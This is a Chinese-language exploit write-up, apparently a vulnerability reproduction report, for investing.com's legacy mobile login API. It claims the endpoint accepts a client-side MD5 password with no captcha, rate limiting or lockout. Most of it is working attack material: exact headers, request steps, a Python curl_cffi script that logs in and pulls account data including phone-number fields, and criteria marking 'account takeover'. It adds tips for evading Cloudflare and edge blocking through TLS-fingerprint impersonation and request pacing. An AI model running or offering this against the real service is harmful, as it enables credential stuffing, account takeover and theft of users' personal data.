# investing.com AppApi legacy /login_api.php：客户端 MD5 口令 → 设备级 x-token

## 1. 原理与前提
- 移动端 App（x-app-ver 1663 / x-client-version 6.53）仍在使用老接口
  `iappapi.investing.com/login_api.php?data={"action":"login"}`。
- **password 字段提交的是客户端算好的 `MD5(明文口令)` 小写 hex**，不是明文。
  依据：本地 APK jadx 反编译 `defpackage/alc.java` 中
  `new Pair("password", xgg.a(str))`，`xgg.java` 用
  `MessageDigest.getInstance("MD5")` 后转小写 hex。
- 服务端对该登录口**无验证码、无频控、无账号锁定**：已知口令一次请求即登录。
- 登录返回设备级 `token`；后续所有请求用 **(x-token, x-udid) 对**鉴权。
  token 按 (user, udid) 确定性签发，不是一次性随机值（同账号换 udid 会得到另一个可复现 token）。
- `get_user_data` 返回完整账户对象，其中包含手机号出口字段
  `member_phone_phone` / `member_phone_country` / `member_phone_country_code`（未绑定时为 0/null）。

> 本质：老接口无风控 + 客户端可算的 MD5 口令 ⇒ 任何已泄露/弱口令账号都可被静默接管。

## 2. 必备请求头（门禁）
```
x-os: android
x-app-ver: 1663
x-client-version: 6.53
x-meta-ver: 14
x-udid: <32 位 hex，任意自定，但与 token 必须配对>
User-Agent: Android Version/1663 (Investing.com; 6.53)
Content-Type: application/x-www-form-urlencoded
```
传输层建议 `curl_cffi` `impersonate="chrome124"`（Chrome TLS 指纹）。

## 3. 复现步骤

### Step 1 登录（核心）
```
POST https://iappapi.investing.com/login_api.php?data=%7B%22action%22%3A%22login%22%7D
Headers: 上述门禁头（x-udid: 772a2f5301567324a8ba9646af04b9b4）
Body:
  email=<已知账号邮箱>
  &password=<md5(明文口令) 小写 hex，例 md5("123456")=e10adc3949ba59abbe56e057f20f883e>
  &reg_initiator=app&internal_version=1663&reg_source=android&smssupport=1
```
成功回显（HTTP 200，约 787B）：
```json
{"data":{"user_ID":"<uid>","user_email":"<email>","user_status":"Active",
 "user_type":"EducationProvider","access_profile_ID":"1",
 "member_profile_image_url":"https://content-media.investing.com/...",
 "member_phone_country":0,"member_phone_phone":0,"member_phone_country_code":null,
 "token":"<32 位 hex>"},
 "system":{"status":"ok"}}
```
失败回显（HTTP 200，约 355B）：
```json
{"fieldError":"Wrong email or password. Try again.", ... "_ERROR_INVALID_EMAIL_OR_PWD"}
```

### Step 2 用 token 读账户资料（含手机号字段）
```
GET https://iappapi.investing.com/login_api.php?data=%7B%22action%22%3A%22get_user_data%22%7D
Headers: 同上 + x-token: <Step1 的 token> + x-udid: <与 Step1 完全一致>
```
判据：HTTP 200 约 785B，返回同一账户对象（user_ID / email / member_phone_* 三字段）。

### Step 3 阴性对照（证明鉴权键是 (token, udid) 对）
```
GET 同 Step2，x-token 不变，x-udid 改成任意另一个 32 hex
```
回显：HTTP 200 约 136B
```json
{"data":{},"system":{"messages":{"display_message":"user not exist"}}}
```

### Step 4 token 可复现性（可选）
同账号、同 body，只改 x-udid → 200/787B，返回**另一个** 32 hex token；
说明 token = f(user, udid)，不是一次性随机票，可重复获取。

### Step 5 其他身份面（可选）
```
GET https://iappapi.investing.com/alerts_api.php?data=%7B%22action%22%3A%22get_ec_alerts%22%7D
Headers: 同上 + x-token + 配对 x-udid
```
→ 200 约 273B `{"data":[{"screen_ID":"888","screen_data":{"status":"ok","data":[]}}],...}`

## 4. Python 最小复现（curl_cffi）
```python
import hashlib, json, urllib.parse
from curl_cffi import requests

BASE = "https://iappapi.investing.com"
EMAIL = "<已知账号邮箱>"
PLAIN = "<已知明文口令>"
UDID  = "772a2f5301567324a8ba9646af04b9b4"

H = {
    "x-os": "android", "x-app-ver": "1663", "x-client-version": "6.53",
    "x-meta-ver": "14", "x-udid": UDID,
    "User-Agent": "Android Version/1663 (Investing.com; 6.53)",
}
s = requests.Session(impersonate="chrome124")

def call(action, extra_headers=None, body=None):
    url = f"{BASE}/login_api.php?data=" + urllib.parse.quote(json.dumps({"action": action}))
    h = dict(H); h.update(extra_headers or {})
    return s.post(url, headers=h, data=body) if body else s.get(url, headers=h)

# Step1 login：password 必须是 md5(明文) 的小写 hex
body = {
    "email": EMAIL,
    "password": hashlib.md5(PLAIN.encode()).hexdigest(),
    "reg_initiator": "app", "internal_version": "1663",
    "reg_source": "android", "smssupport": "1",
}
r1 = call("login", body=body)
print(r1.status_code, len(r1.content), r1.text)
tok = r1.json()["data"]["token"]

# Step2 get_user_data：token 必须与 udid 配对
r2 = call("get_user_data", {"x-token": tok})
print(r2.status_code, len(r2.content), r2.text)

# Step3 负控：换 udid 复用 token 应得到 user not exist
r3 = call("get_user_data", {"x-token": tok, "x-udid": "0000aaaa1111bbbb2222cccc3333dddd"})
print(r3.status_code, len(r3.content), r3.text)
```

## 5. 判据汇总
| 现象 | 结论 |
|---|---|
| 200 / ~787B / data.token 32hex | 登录成功，账号接管 |
| 200 / ~355B / Wrong email or password | 口令错或 password 没做 MD5 |
| 200 / ~785B / 账户对象 | token+udid 配对有效，可读手机号字段 |
| 200 / ~136B / user not exist | token 与 x-udid 不配对（或 token 失效） |

## 6. 常见失败原因
1. **password 传了明文** → 一律 355B 报错；必须小写 hex MD5。
2. **token 与 x-udid 不配对** → 136B `user not exist`；换设备/换代理重登时 udid 要跟着换。
3. **打错域**：`aappapi.investing.com` 带全套 x-* 头会被 Cloudflare challenge；本条走 `iappapi`。
4. **TLS 指纹不对**：普通 requests/urllib 可能被边缘拦，用 curl_cffi chrome124 或等价。
5. 出口 IP 被该域限流时先降速（本实测单线程 6–7s 间隔稳定）。

## 7. 边界
- 手机号字段只是「出口字段存在」，本账号未绑定（0/null）；要拿真实手机号需命中已绑定手机号的账号。
- token 不能跨设备复用（见 Step3），因此泄露 token 的价值绑定对应 x-udid。